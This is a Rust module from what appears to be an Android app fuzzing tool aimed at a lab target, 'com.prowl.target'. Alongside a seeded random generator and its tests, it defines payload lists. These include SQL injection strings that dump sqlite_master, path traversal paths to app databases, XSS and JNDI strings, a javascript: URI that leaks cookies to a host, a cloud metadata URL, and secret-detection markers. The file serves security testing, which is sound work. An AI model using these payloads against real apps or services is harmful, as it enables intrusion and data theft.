#[derive(Clone, Copy, Debug)]
pub struct Rng {
    state: u64,
}

impl Rng {
    pub fn new(seed: u64) -> Self {
        Self {
            state: seed ^ 0x9E37_79B9_7F4A_7C15,
        }
    }

    pub fn next_u64(&mut self) -> u64 {
        self.state = self.state.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = self.state;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^ (z >> 31)
    }

    pub fn below(&mut self, bound: usize) -> usize {
        if bound == 0 {
            0
        } else {
            (self.next_u64() % bound as u64) as usize
        }
    }

    pub fn choice<'a, T>(&mut self, items: &'a [T]) -> Option<&'a T> {
        if items.is_empty() {
            None
        } else {
            items.get(self.below(items.len()))
        }
    }

    pub fn chance(&mut self, one_in: u64) -> bool {
        one_in != 0 && self.next_u64() % one_in == 0
    }

    pub fn flag(&mut self) -> bool {
        self.next_u64() & 1 == 0
    }
}

pub const HOSTILE_STRINGS: &[&str] = &[
    "",
    " ",
    "null",
    "%s%s%s%s%n",
    "{{7*7}}",
    "${jndi:ldap://127.0.0.1/a}",
    "../../../../data/data/",
    "../../databases/",
    "'\"><svg/onload=alert(1)>",
    "' OR '1'='1",
    "1;DROP TABLE notes;--",
    "\u{202e}gnp.txt",
    "line1\nline2\rline3",
    "A_VERY_LONG_VALUE_PLACEHOLDER",
    "0x7fffffff",
    "-1",
    "file:///system/etc/hosts",
    "content://com.prowl.target.notes/notes",
    "\u{0000}truncated",
    "πλ中文🔥",
];

pub const BOUNDARY_INTS: &[i64] = &[
    0,
    1,
    -1,
    2,
    255,
    256,
    65_535,
    65_536,
    2_147_483_647,
    -2_147_483_648,
    2_147_483_648,
    -2_147_483_649,
    9_223_372_036_854_775_807,
];

pub const HOSTILE_URIS: &[&str] = &[
    "file:///data/local/tmp/prowl",
    "file:///proc/self/environ",
    "content://com.prowl.target.notes/notes",
    "content://settings/system",
    "javascript:document.location='http://127.0.0.1/'+document.cookie",
    "http://169.254.169.254/latest/meta-data/",
    "https://prowl.invalid/collect?marker=PROWLDEEPLINK",
    "about:blank",
    "data:text/html,<script>fetch('http://127.0.0.1')</script>",
    "intent://scan/#Intent;scheme=zxing;package=com.prowl.target;end",
    "market://details?id=com.prowl.target",
    "tel:+100000000000",
];

pub const EXTRA_KEYS: &[&str] = &[
    "url",
    "uri",
    "link",
    "path",
    "file",
    "filename",
    "token",
    "auth",
    "cmd",
    "command",
    "action",
    "id",
    "user",
    "username",
    "account",
    "admin",
    "is_admin",
    "grant",
    "debug",
    "redirect",
    "next",
    "return_url",
    "callback",
    "data",
    "payload",
    "body",
    "json",
    "html",
    "query",
    "n",
    "count",
    "index",
    "key",
    "secret",
    "note",
    "message",
];

pub const ACTIONS: &[&str] = &[
    "android.intent.action.VIEW",
    "android.intent.action.MAIN",
    "android.intent.action.SEND",
    "android.intent.action.EDIT",
    "android.intent.action.GET_CONTENT",
    "android.intent.action.PICK",
    "com.prowl.target.action.ADMIN",
    "com.prowl.target.action.RESET",
    "",
];

pub const INTENT_FLAGS: &[&str] = &[
    "0x10000000",
    "0x00008000",
    "0x00000001",
    "0x04000000",
    "0x20000000",
    "0x00000010",
];

pub const SQLI_SELECTION: &[&str] = &[
    "1=1",
    "1=1) UNION SELECT name, sql, type, 4 FROM sqlite_master--",
    "1=1 OR 1=1--",
    "title = 'x' OR '1'='1'",
    "1=1;--",
    "0=1 UNION SELECT 1,2,3,4--",
];

pub const SQLI_PROJECTION: &[&str] = &[
    "sql",
    "* FROM sqlite_master--",
    "name, sql, type, 1 FROM sqlite_master--",
    "count(*)",
    "(SELECT group_concat(name) FROM sqlite_master)",
    "hex(randomblob(1))",
];

pub const SQL_ERROR_MARKERS: &[&str] = &[
    "SQLiteException",
    "no such column",
    "no such table",
    "syntax error",
    "unrecognized token",
    "near \"",
    "1 values for 2 columns",
];

pub const TRAVERSAL_PAYLOADS: &[&str] = &[
    "../databases/lab.db",
    "../../databases/lab.db",
    "../../../../data/data/com.prowl.target/databases/lab.db",
    "..%2F..%2Fdatabases%2Flab.db",
    "....//....//databases/lab.db",
    "/data/data/com.prowl.target/shared_prefs/lab.xml",
    "../shared_prefs/lab.xml",
    "../secret/flag.txt",
    "%2e%2e/secret/flag.txt",
];

pub const PROVIDER_PATHS: &[&str] = &[
    "", "/", "notes", "note", "notes/1", "notes/0", "files", "file", "config", "settings", "data",
    "users", "user", "accounts", "secret", "secrets", "keys", "cache", "database", "db", "export",
    "all",
];

pub const SECRET_MARKERS: &[&str] = &[
    "password",
    "passwd",
    "secret",
    "token",
    "api_key",
    "apikey",
    "api-key",
    "authorization",
    "bearer",
    "private_key",
    "-----BEGIN",
    "session",
    "credential",
    "AIza",
    "ghp_",
    "xox",
    "PROWL{",
];

pub fn long_string(len: usize) -> String {
    "A".repeat(len)
}

pub fn expand(sample: &str) -> String {
    if sample == "A_VERY_LONG_VALUE_PLACEHOLDER" {
        long_string(200_000)
    } else {
        sample.to_string()
    }
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::expect_used)]
    use super::Rng;

    #[test]
    fn rng_is_deterministic_for_a_seed() {
        let mut a = Rng::new(42);
        let mut b = Rng::new(42);
        for _ in 0..64 {
            assert_eq!(a.next_u64(), b.next_u64());
        }
    }

    #[test]
    fn rng_differs_across_seeds() {
        let mut a = Rng::new(1);
        let mut b = Rng::new(2);
        let diff = (0..16).filter(|_| a.next_u64() != b.next_u64()).count();
        assert!(diff > 8);
    }

    #[test]
    fn below_stays_in_range() {
        let mut r = Rng::new(7);
        for _ in 0..1000 {
            assert!(r.below(10) < 10);
        }
        assert_eq!(r.below(0), 0);
    }
}
